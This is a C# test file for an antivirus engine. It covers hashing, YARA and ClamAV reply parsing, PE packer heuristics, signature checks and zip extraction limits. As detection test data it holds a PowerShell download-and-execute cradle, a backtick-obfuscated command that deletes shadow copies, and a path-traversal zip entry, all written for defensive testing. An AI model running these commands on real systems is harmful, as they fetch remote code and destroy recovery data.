using System.IO.Compression;
using System.Text;
using Santalla.Core.Models;
using Santalla.Engine;
using Santalla.Engine.ClamAv;
using Santalla.Engine.Hashing;
using Santalla.Engine.Heuristics;
using Santalla.Engine.Yara;

namespace Santalla.Tests;

public class EngineTests : IDisposable
{
    private readonly TestEnv _env = new();

    [Fact]
    public void Hasher_matches_known_vectors()
    {
        var h = FileHasher.Compute(new MemoryStream("abc"u8.ToArray()));
        Assert.Equal("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad", h.Sha256);
        Assert.Equal("a9993e364706816aba3e25717850c26c9cd0d89d", h.Sha1);
        Assert.Equal("900150983cd24fb0d6963f7d28e17f72", h.Md5);
        Assert.Equal(3, h.Size);
    }

    [Fact]
    public void Yara_output_line_parsing_handles_spaces_and_meta()
    {
        var path = @"C:\Some Dir\file name.exe";
        // Formato real de yara64 4.6: los enteros se imprimen como "severity =80".
        var line = $"ns0:Rule_X [author=\"a, b\",severity =80,threat_name=\"Fam.X\"] {path}";
        var m = YaraCli.ParseLine(line, [path])!.Value;
        Assert.Equal(path, m.Path);
        Assert.Equal("ns0", m.Match.Namespace);
        Assert.Equal("Rule_X", m.Match.Rule);
        Assert.Equal("80", m.Match.Meta["severity"]);
        Assert.Equal("a, b", m.Match.Meta["author"]);
        Assert.Equal("Fam.X", m.Match.Meta["threat_name"]);
    }

    [Theory]
    [InlineData("stream: OK", false, null)]
    [InlineData("stream: Win.Test.EICAR_HDB-1 FOUND", true, "Win.Test.EICAR_HDB-1")]
    [InlineData("INSTREAM size limit exceeded. ERROR", false, null)]
    public void Clamd_reply_parsing(string reply, bool infected, string? sig)
    {
        var r = ClamdClient.Parse(reply);
        Assert.Equal(infected, r.Infected);
        Assert.Equal(sig, r.Signature);
        if (!infected && reply.Contains("ERROR")) Assert.NotNull(r.Error);
    }

    [Fact]
    public void Cvd_header_date_parsing()
    {
        Assert.Equal(new DateTimeOffset(2026, 12, 7, 9, 21, 0, TimeSpan.Zero), ClamAvManager.ParseCvdDate("07 Dec 2026 09-21 +0000"));
        Assert.Null(ClamAvManager.ParseCvdDate("basura"));
    }

    [Fact]
    public async Task Script_heuristics_flag_download_cradle_but_not_admin_script()
    {
        using var rt = _env.Runtime();
        var engine = new ScriptHeuristicEngine(rt.Db.Behavior);
        // Cadena construida en tiempo de ejecución para no incrustar el patrón en el ensamblado de pruebas.
        var cradle = string.Concat("IEX (New-Object Net.Web", "Client).Download", "String('http://x.test/a.ps1')");
        var bad = TestEnv.Target(_env.File("bad.ps1", cradle + "\n-WindowStyle Hidden -ExecutionPolicy Bypass"));
        var good = TestEnv.Target(_env.File("good.ps1", "Get-ChildItem C:\\Logs | Where-Object Length -gt 1MB | Remove-Item -WhatIf"));
        var r = await engine.AnalyzeAsync([bad, good], CancellationToken.None);
        Assert.True(r.ContainsKey(bad));
        Assert.Contains(r[bad], f => f.RuleId == "ps.download_exec");
        Assert.False(r.ContainsKey(good));
    }

    [Fact]
    public async Task Script_heuristics_see_through_backtick_obfuscation()
    {
        using var rt = _env.Runtime();
        var engine = new ScriptHeuristicEngine(rt.Db.Behavior);
        var t = TestEnv.Target(_env.File("obf.ps1", "v`ssad`min delete sha`dows /all /quiet"));
        var r = await engine.AnalyzeAsync([t], CancellationToken.None);
        Assert.Contains(r[t], f => f.RuleId == "ransom.shadow_delete");
    }

    [Fact]
    public void Pe_parser_reads_system_binary()
    {
        var notepad = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "System32", "notepad.exe");
        var pe = PeFile.TryParse(File.ReadAllBytes(notepad));
        Assert.NotNull(pe);
        Assert.True(pe!.Sections.Count >= 3);
        Assert.Contains(pe.ImportedDlls, d => d.StartsWith("kernel32") || d.StartsWith("api-ms-win"));
        Assert.Null(PeFile.TryParse(Encoding.ASCII.GetBytes("MZ" + new string('x', 200))));
    }

    [Fact]
    public async Task Pe_heuristics_detect_packer_section_and_double_extension()
    {
        using var rt = _env.Runtime();
        var bytes = File.ReadAllBytes(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "System32", "notepad.exe"));
        // Renombra la primera sección a UPX0 (muestra sintética, no ejecutable).
        var lfanew = BitConverter.ToInt32(bytes, 0x3C);
        var optSize = BitConverter.ToUInt16(bytes, lfanew + 4 + 16);
        var sec = lfanew + 24 + optSize;
        Encoding.ASCII.GetBytes("UPX0\0\0\0\0").CopyTo(bytes, sec);
        var t = TestEnv.Target(_env.File("factura.pdf.exe", bytes));
        var r = await new PeHeuristicEngine(rt.Db.Behavior).AnalyzeAsync([t], CancellationToken.None);
        Assert.Contains(r[t], f => f.RuleId == "pe.packer" && f.ThreatName == "Heur.PE.Packed.UPX");
        Assert.Contains(r[t], f => f.RuleId == "pe.double_extension");
    }

    /// <summary>Copia de notepad con la primera sección modificada (muestra sintética, nunca se ejecuta).</summary>
    private static byte[] NotepadWithFirstSection(string? name = null, uint? orCharacteristics = null, uint? andCharacteristics = null)
    {
        var bytes = File.ReadAllBytes(Path.Combine(Environment.SystemDirectory, "notepad.exe"));
        var lfanew = BitConverter.ToInt32(bytes, 0x3C);
        var sec = lfanew + 24 + BitConverter.ToUInt16(bytes, lfanew + 4 + 16);
        if (name is not null) Encoding.ASCII.GetBytes(name.PadRight(8, '\0')).CopyTo(bytes, sec);
        var ch = BitConverter.ToUInt32(bytes, sec + 36);
        if (orCharacteristics is { } o) ch |= o;
        if (andCharacteristics is { } a) ch &= a;
        BitConverter.GetBytes(ch).CopyTo(bytes, sec + 36);
        return bytes;
    }

    [Fact]
    public async Task Known_packer_symptoms_count_once_and_entry_point_in_non_executable_section_is_flagged()
    {
        using var rt = _env.Runtime();
        var engine = new PeHeuristicEngine(rt.Db.Behavior);

        // UPX identificado + sección W+X: solo cuenta el empaquetador, no sus síntomas.
        var upx = TestEnv.Target(_env.File("upx.exe", NotepadWithFirstSection("UPX1", orCharacteristics: 0x80000000)));
        var r1 = (await engine.AnalyzeAsync([upx], CancellationToken.None))[upx];
        Assert.Contains(r1, f => f.RuleId == "pe.packer");
        Assert.DoesNotContain(r1, f => f.RuleId is "pe.wx_section" or "pe.packing_symptoms");

        // Sin permiso de ejecución ni marca de código en la sección del punto de entrada.
        var noExec = TestEnv.Target(_env.File("noexec.exe", NotepadWithFirstSection(andCharacteristics: ~0x20000020u)));
        var r2 = (await engine.AnalyzeAsync([noExec], CancellationToken.None))[noExec];
        Assert.Contains(r2, f => f.RuleId == "pe.ep_not_executable");
    }

    [Fact]
    public void Packer_detector_distinguishes_installers_from_packers()
    {
        var bytes = File.ReadAllBytes(Path.Combine(Environment.SystemDirectory, "notepad.exe"));
        var withOverlay = bytes.Concat(Encoding.ASCII.GetBytes("....NullsoftInst....")).Concat(new byte[4096]).ToArray();
        var pe = PeFile.TryParse(withOverlay)!;
        Assert.True(pe.OverlaySize > 0);
        var m = Assert.Single(PackerDetector.Detect(pe, withOverlay));
        Assert.Equal(PackerKind.Installer, m.Kind);
        Assert.Empty(PackerDetector.Detect(PeFile.TryParse(bytes)!, bytes));
    }

    [Fact]
    public async Task Authenticode_recognises_catalog_signed_windows_binary()
    {
        var notepad = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "System32", "notepad.exe");
        var r = await new DigitalSignatureEngine().AnalyzeAsync([TestEnv.Target(notepad)], CancellationToken.None);
        Assert.Contains(r.Values.SelectMany(x => x), f => f.RuleId.StartsWith("sig.valid") && f.Weight < 0);
    }

    [Fact]
    public async Task Authenticode_detects_tampered_signed_file()
    {
        // Un PE con firma incrustada modificado tras firmarse → TRUST_E_BAD_DIGEST.
        var signed = Directory.EnumerateFiles(Path.GetDirectoryName(typeof(object).Assembly.Location)!, "*.dll")
            .FirstOrDefault(f => DigitalSignatureEngine.Verify(f) is (0, "embedded"));
        Assert.NotNull(signed); // las DLL del runtime de .NET llevan firma Authenticode incrustada
        var bytes = File.ReadAllBytes(signed!);
        bytes[0x200] ^= 0xFF;
        var t = TestEnv.Target(_env.File("tampered.dll", bytes));
        var r = await new DigitalSignatureEngine().AnalyzeAsync([t], CancellationToken.None);
        Assert.Contains(r[t], f => f.RuleId == "sig.tampered");
    }

    [Fact]
    public void Zip_extraction_enforces_limits_and_rejects_traversal()
    {
        var zipPath = Path.Combine(_env.Work, "t.zip");
        using (var z = ZipFile.Open(zipPath, ZipArchiveMode.Create))
        {
            using (var s = z.CreateEntry("../../evil.txt").Open()) s.Write("x"u8);
            using (var s = z.CreateEntry("bomb.bin", CompressionLevel.Optimal).Open()) s.Write(new byte[5_000_000]);
            using (var s = z.CreateEntry("ok.txt").Open()) s.Write("hola"u8);
        }
        var r = Engine.Archives.ArchiveExtractor.ExtractZip(zipPath, Path.Combine(_env.Work, "out"), new Core.Config.ScanLimits(), CancellationToken.None);
        Assert.Contains(r.Problems, p => p.Contains("ruta sospechosa"));
        Assert.Contains(r.Problems, p => p.Contains("bomba"));
        Assert.Contains(r.Entries, e => e.EntryName == "ok.txt");
        Assert.All(r.Entries, e => Assert.StartsWith(Path.Combine(_env.Work, "out"), e.PhysicalPath));
    }

    public void Dispose() => _env.Dispose();
}
